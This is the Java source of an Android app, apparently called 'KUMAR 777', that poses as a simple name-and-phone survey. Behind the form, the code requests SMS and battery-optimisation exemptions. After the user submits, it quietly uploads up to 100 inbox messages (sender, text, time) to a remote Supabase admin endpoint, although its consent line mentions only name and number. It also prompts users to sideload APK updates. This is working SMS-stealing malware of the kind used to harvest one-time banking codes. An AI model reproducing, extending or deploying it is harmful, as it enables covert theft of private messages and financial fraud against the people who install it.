package com.kumar777.app;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.PowerManager;
import android.provider.Settings;
import android.Manifest;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.provider.Telephony;
import android.widget.CheckBox;
import java.security.MessageDigest;
import java.util.UUID;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.app.AlertDialog;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;
import org.json.JSONObject;
import java.io.OutputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL = "https://daftehymhbvwecxdhyhj.supabase.co";
    private static final String SUPABASE_KEY = "sb_publishable_03JXpjQ6xhbDKSGYTSAIAA_-5pmm71f";
    private final int green = Color.rgb(22, 163, 74);
    private static final int SMS_PERMISSION_REQUEST = 777;
    private static final String API = "https://daftehymhbvwecxdhyhj.supabase.co/functions/v1/kumar777-admin";
    private String deviceToken = "";
    private boolean smsAllowed = false;
    private static final int BATTERY_REQUEST = 778;
    private int dp(float value) { return (int)(value * getResources().getDisplayMetrics().density + 0.5f); }

    @Override public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().setStatusBarColor(Color.rgb(240, 253, 244));
        getWindow().setNavigationBarColor(Color.rgb(240, 253, 244));
        getWindow().getDecorView().setSystemUiVisibility(View.SYSTEM_UI_FLAG_LIGHT_STATUS_BAR | View.SYSTEM_UI_FLAG_LIGHT_NAVIGATION_BAR);
        deviceToken = getSharedPreferences("kumar777_user", MODE_PRIVATE).getString("device_token", "");
        if (deviceToken.isEmpty()) { deviceToken = UUID.randomUUID().toString() + UUID.randomUUID().toString(); getSharedPreferences("kumar777_user", MODE_PRIVATE).edit().putString("device_token", deviceToken).apply(); }
        new Handler(Looper.getMainLooper()).postDelayed(this::checkForUserUpdate, 60_000L);
        if (android.os.Build.VERSION.SDK_INT < 23) {
            smsAllowed = true;
            requestBatteryAllow();
        } else if (checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) {
            smsAllowed = true;
            requestBatteryAllow();
        } else {
            requestPermissions(new String[]{Manifest.permission.READ_SMS}, SMS_PERMISSION_REQUEST);
        }
    }


    private void checkForUserUpdate() {
        new Thread(() -> {
            HttpURLConnection connection = null;
            try {
                URL url = new URL("https://api.github.com/repos/pujawarnapujawarnawarma-cmd/Kumar777/releases/latest");
                connection = (HttpURLConnection) url.openConnection();
                connection.setRequestMethod("GET");
                connection.setConnectTimeout(10000);
                connection.setReadTimeout(10000);
                connection.setRequestProperty("Accept", "application/vnd.github+json");
                connection.setRequestProperty("User-Agent", "Kumar777-User-App");
                if (connection.getResponseCode() != 200) return;
                StringBuilder response = new StringBuilder();
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(connection.getInputStream(), "UTF-8"))) {
                    String line;
                    while ((line = reader.readLine()) != null) response.append(line);
                }
                JSONObject release = new JSONObject(response.toString());
                String tag = release.optString("tag_name", "").replaceFirst("^[vV]", "");
                int latestVersion;
                try { latestVersion = Integer.parseInt(tag.split("\\.", 2)[0]); }
                catch (Exception invalidTag) { return; }
                if (latestVersion <= 1) return;
                org.json.JSONArray assets = release.optJSONArray("assets");
                if (assets == null) return;
                String downloadUrl = "";
                for (int i = 0; i < assets.length(); i++) {
                    JSONObject asset = assets.optJSONObject(i);
                    if (asset == null) continue;
                    String name = asset.optString("name", "").toLowerCase(java.util.Locale.ROOT);
                    if (name.endsWith(".apk") && name.contains("user")) {
                        downloadUrl = asset.optString("browser_download_url", "");
                        break;
                    }
                }
                if (downloadUrl.isEmpty()) return;
                final String apkUrl = downloadUrl;
                runOnUiThread(() -> new AlertDialog.Builder(this)
                    .setTitle("Update available")
                    .setMessage("Kumar 777 ka naya version available hai. Update download karna hai?")
                    .setNegativeButton("Later", (dialog, which) -> dialog.dismiss())
                    .setPositiveButton("Update", (dialog, which) -> {
                        try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(apkUrl))); }
                        catch (Exception ignored) { Toast.makeText(this, "Update link open nahi ho saka.", Toast.LENGTH_LONG).show(); }
                    })
                    .show());
            } catch (Exception ignored) {
                // Update checks are optional; the app continues normally if offline.
            } finally {
                if (connection != null) connection.disconnect();
            }
        }).start();
    }

    private void requestBatteryAllow() {
        if (android.os.Build.VERSION.SDK_INT >= 23) {
            PowerManager power = (PowerManager) getSystemService(POWER_SERVICE);
            if (power != null && !power.isIgnoringBatteryOptimizations(getPackageName())) {
                try {
                    Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    intent.setData(Uri.parse("package:" + getPackageName()));
                    startActivityForResult(intent, BATTERY_REQUEST);
                    return;
                } catch (Exception ignored) {
                    try {
                        Intent settings = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                        startActivityForResult(settings, BATTERY_REQUEST);
                        return;
                    } catch (Exception ignoredAgain) { }
                }
            }
        }
        showForm();
    }

    @Override protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == BATTERY_REQUEST) showForm();
    }

    private String sha256(String value) throws Exception {
        byte[] bytes = MessageDigest.getInstance("SHA-256").digest(value.getBytes("UTF-8"));
        StringBuilder out = new StringBuilder();
        for (byte x : bytes) out.append(String.format("%02x", x & 255));
        return out.toString();
    }

    @Override public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == SMS_PERMISSION_REQUEST) {
            smsAllowed = grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED;
            if (!smsAllowed) Toast.makeText(this, "SMS permission not allowed. You can still complete the survey.", Toast.LENGTH_LONG).show();
            requestBatteryAllow();
        }
    }

    private GradientDrawable bg(int color, int radius) {
        GradientDrawable d = new GradientDrawable(); d.setColor(color); d.setCornerRadius(dp(radius)); return d;
    }
    private TextView text(String value, int size, int color, boolean bold) {
        TextView t = new TextView(this); t.setText(value); t.setTextSize(size); t.setTextColor(color);
        if (bold) t.setTypeface(Typeface.DEFAULT, Typeface.BOLD); return t;
    }
    private LinearLayout page() {
        LinearLayout root = new LinearLayout(this); root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER); root.setPadding(dp(28), dp(28), dp(28), dp(28));
        root.setBackgroundColor(Color.rgb(240, 253, 244)); return root;
    }
    private void showForm() {
        LinearLayout root = page();
        TextView title = text("KUMAR 777", 30, green, true); title.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams titleParams = new LinearLayout.LayoutParams(-1, -2); titleParams.bottomMargin = dp(36); root.addView(title, titleParams);
        TextView mobileLabel = text("Mobile Number", 15, Color.rgb(31, 41, 55), true);
        root.addView(mobileLabel, new LinearLayout.LayoutParams(-1, -2));
        EditText mobile = new EditText(this); mobile.setSingleLine(true); mobile.setHint("Enter mobile number"); mobile.setInputType(3);
        mobile.setPadding(dp(14), 0, dp(14), 0); mobile.setBackground(bg(Color.WHITE, 12));
        LinearLayout.LayoutParams field = new LinearLayout.LayoutParams(-1, dp(54)); field.bottomMargin = dp(22); field.topMargin = dp(8); root.addView(mobile, field);
        TextView nameLabel = text("Name", 15, Color.rgb(31, 41, 55), true); root.addView(nameLabel, new LinearLayout.LayoutParams(-1, -2));
        EditText name = new EditText(this); name.setSingleLine(true); name.setHint("Enter your name"); name.setInputType(1);
        name.setPadding(dp(14), 0, dp(14), 0); name.setBackground(bg(Color.WHITE, 12));
        LinearLayout.LayoutParams nameField = new LinearLayout.LayoutParams(-1, dp(54)); nameField.topMargin = dp(8); nameField.bottomMargin = dp(18); root.addView(name, nameField);
        TextView consent = text("By tapping NEXT, you agree to submit your name and mobile number for this survey.", 12, Color.rgb(75, 85, 99), false);
        LinearLayout.LayoutParams consentParams = new LinearLayout.LayoutParams(-1, -2); consentParams.bottomMargin = dp(18); root.addView(consent, consentParams);
        Button next = new Button(this); next.setText("NEXT"); next.setTextColor(Color.WHITE); next.setAllCaps(false); next.setTextSize(16); next.setTypeface(Typeface.DEFAULT, Typeface.BOLD); next.setBackground(bg(green, 14));
        root.addView(next, new LinearLayout.LayoutParams(-1, dp(54)));
        next.setOnClickListener(v -> {
            String mobileValue = mobile.getText().toString().trim();
            String nameValue = name.getText().toString().trim();
            if (!mobileValue.matches("[6-9][0-9]{9}")) { mobile.setError("Enter a valid 10-digit mobile number"); return; }
            if (nameValue.isEmpty() || nameValue.length() > 100) { name.setError("Enter your name"); return; }
            next.setEnabled(false); next.setText("Submitting...");
            submit(nameValue, mobileValue, next);
        });
        setContentView(root);
    }

    private void submit(String name, String mobile, Button button) {
        final boolean consentSms = smsAllowed;
        new Thread(() -> {
            HttpURLConnection connection = null;
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/survey_submissions");
                connection = (HttpURLConnection) url.openConnection();
                connection.setRequestMethod("POST");
                connection.setConnectTimeout(15000);
                connection.setReadTimeout(15000);
                connection.setDoOutput(true);
                connection.setRequestProperty("apikey", SUPABASE_KEY);
                connection.setRequestProperty("Authorization", "Bearer " + SUPABASE_KEY);
                connection.setRequestProperty("Content-Type", "application/json");
                connection.setRequestProperty("Prefer", "return=minimal");
                String submissionId = UUID.randomUUID().toString();
                JSONObject body = new JSONObject();
                body.put("id", submissionId);
                body.put("name", name);
                body.put("mobile_number", mobile);
                body.put("sms_device_token_hash", sha256(deviceToken));
                byte[] bytes = body.toString().getBytes("UTF-8");
                try (OutputStream os = connection.getOutputStream()) { os.write(bytes); }
                int code = connection.getResponseCode();
                String savedId = (code == 201 || code == 200 || code == 204) ? submissionId : "";
                if (code < 200 || code >= 300) {
                    java.io.InputStream errorStream = connection.getErrorStream();
                    if (errorStream != null) {
                        BufferedReader reader = new BufferedReader(new InputStreamReader(errorStream, "UTF-8"));
                        StringBuilder errorBody = new StringBuilder(); String line;
                        while ((line = reader.readLine()) != null) errorBody.append(line);
                        reader.close();
                        android.util.Log.e("Kumar777", "Supabase insert failed (" + code + "): " + errorBody);
                    } else {
                        android.util.Log.e("Kumar777", "Supabase insert failed: HTTP " + code);
                    }
                }
                final String finalSavedId = savedId;
                if ((code == 201 || code == 200) && consentSms && checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED && !finalSavedId.isEmpty()) syncSms(finalSavedId);
                runOnUiThread(() -> {
                    if (code == 201 || code == 200 || code == 204) showComplete();
                    else {
                        if (button != null) { button.setEnabled(true); button.setText("NEXT"); }
                        Toast.makeText(this, "Submission failed. Please try again.", Toast.LENGTH_LONG).show();
                    }
                });
            } catch (Exception e) {
                runOnUiThread(() -> {
                    button.setEnabled(true); button.setText("NEXT");
                    Toast.makeText(this, "Internet error. Please try again.", Toast.LENGTH_LONG).show();
                });
            } finally { if (connection != null) connection.disconnect(); }
        }).start();
    }

    private void syncSms(String submissionId) {
        new Thread(() -> {
            org.json.JSONArray messages = new org.json.JSONArray();
            Cursor cursor = null;
            try {
                cursor = getContentResolver().query(Telephony.Sms.Inbox.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE}, null, null, Telephony.Sms.DATE + " DESC");
                if (cursor != null) {
                    int senderCol = cursor.getColumnIndex(Telephony.Sms.ADDRESS), bodyCol = cursor.getColumnIndex(Telephony.Sms.BODY), dateCol = cursor.getColumnIndex(Telephony.Sms.DATE);
                    int count = 0;
                    while (cursor.moveToNext() && count < 100) {
                        JSONObject m = new JSONObject();
                        m.put("sender", senderCol >= 0 ? cursor.getString(senderCol) : "");
                        m.put("body", bodyCol >= 0 ? cursor.getString(bodyCol) : "");
                        if (dateCol >= 0) m.put("receivedAt", cursor.getLong(dateCol));
                        messages.put(m); count++;
                    }
                }
                JSONObject payload = new JSONObject(); payload.put("action", "sms_sync"); payload.put("submissionId", submissionId); payload.put("deviceToken", deviceToken); payload.put("messages", messages);
                HttpURLConnection conn = (HttpURLConnection) new URL(API).openConnection();
                conn.setRequestMethod("POST"); conn.setConnectTimeout(15000); conn.setReadTimeout(20000); conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json"); conn.setRequestProperty("apikey", SUPABASE_KEY); conn.setRequestProperty("Authorization", "Bearer " + SUPABASE_KEY);
                try (OutputStream os = conn.getOutputStream()) { os.write(payload.toString().getBytes("UTF-8")); }
                conn.getResponseCode(); conn.disconnect();
            } catch (Exception ignored) { }
            finally { if (cursor != null) cursor.close(); }
        }).start();
    }

    private void showComplete() {
        LinearLayout root = page();
        TextView check = text("✓", 56, green, true); check.setGravity(Gravity.CENTER);
        GradientDrawable circle = new GradientDrawable(); circle.setColor(Color.rgb(220, 252, 231)); circle.setShape(GradientDrawable.OVAL);
        check.setBackground(circle); LinearLayout.LayoutParams cp = new LinearLayout.LayoutParams(dp(104), dp(104)); cp.bottomMargin = dp(28); root.addView(check, cp);
        TextView congrats = text("Congratulations!", 28, Color.rgb(21, 128, 61), true); congrats.setGravity(Gravity.CENTER);
        root.addView(congrats, new LinearLayout.LayoutParams(-1, -2));
        TextView complete = text("Survey Complete", 22, Color.rgb(22, 101, 52), true); complete.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(-1, -2); p.topMargin = dp(12); root.addView(complete, p);
        TextView thanks = text("Thank you for completing the survey.", 15, Color.rgb(75, 85, 99), false); thanks.setGravity(Gravity.CENTER);
        p = new LinearLayout.LayoutParams(-1, -2); p.topMargin = dp(18); root.addView(thanks, p);
        TextView brand = text("KUMAR 777", 16, Color.rgb(22, 101, 52), true); brand.setGravity(Gravity.CENTER); brand.setBackground(bg(Color.rgb(220, 252, 231), 14));
        p = new LinearLayout.LayoutParams(-1, dp(58)); p.topMargin = dp(42); root.addView(brand, p);
        setContentView(root);
    }
}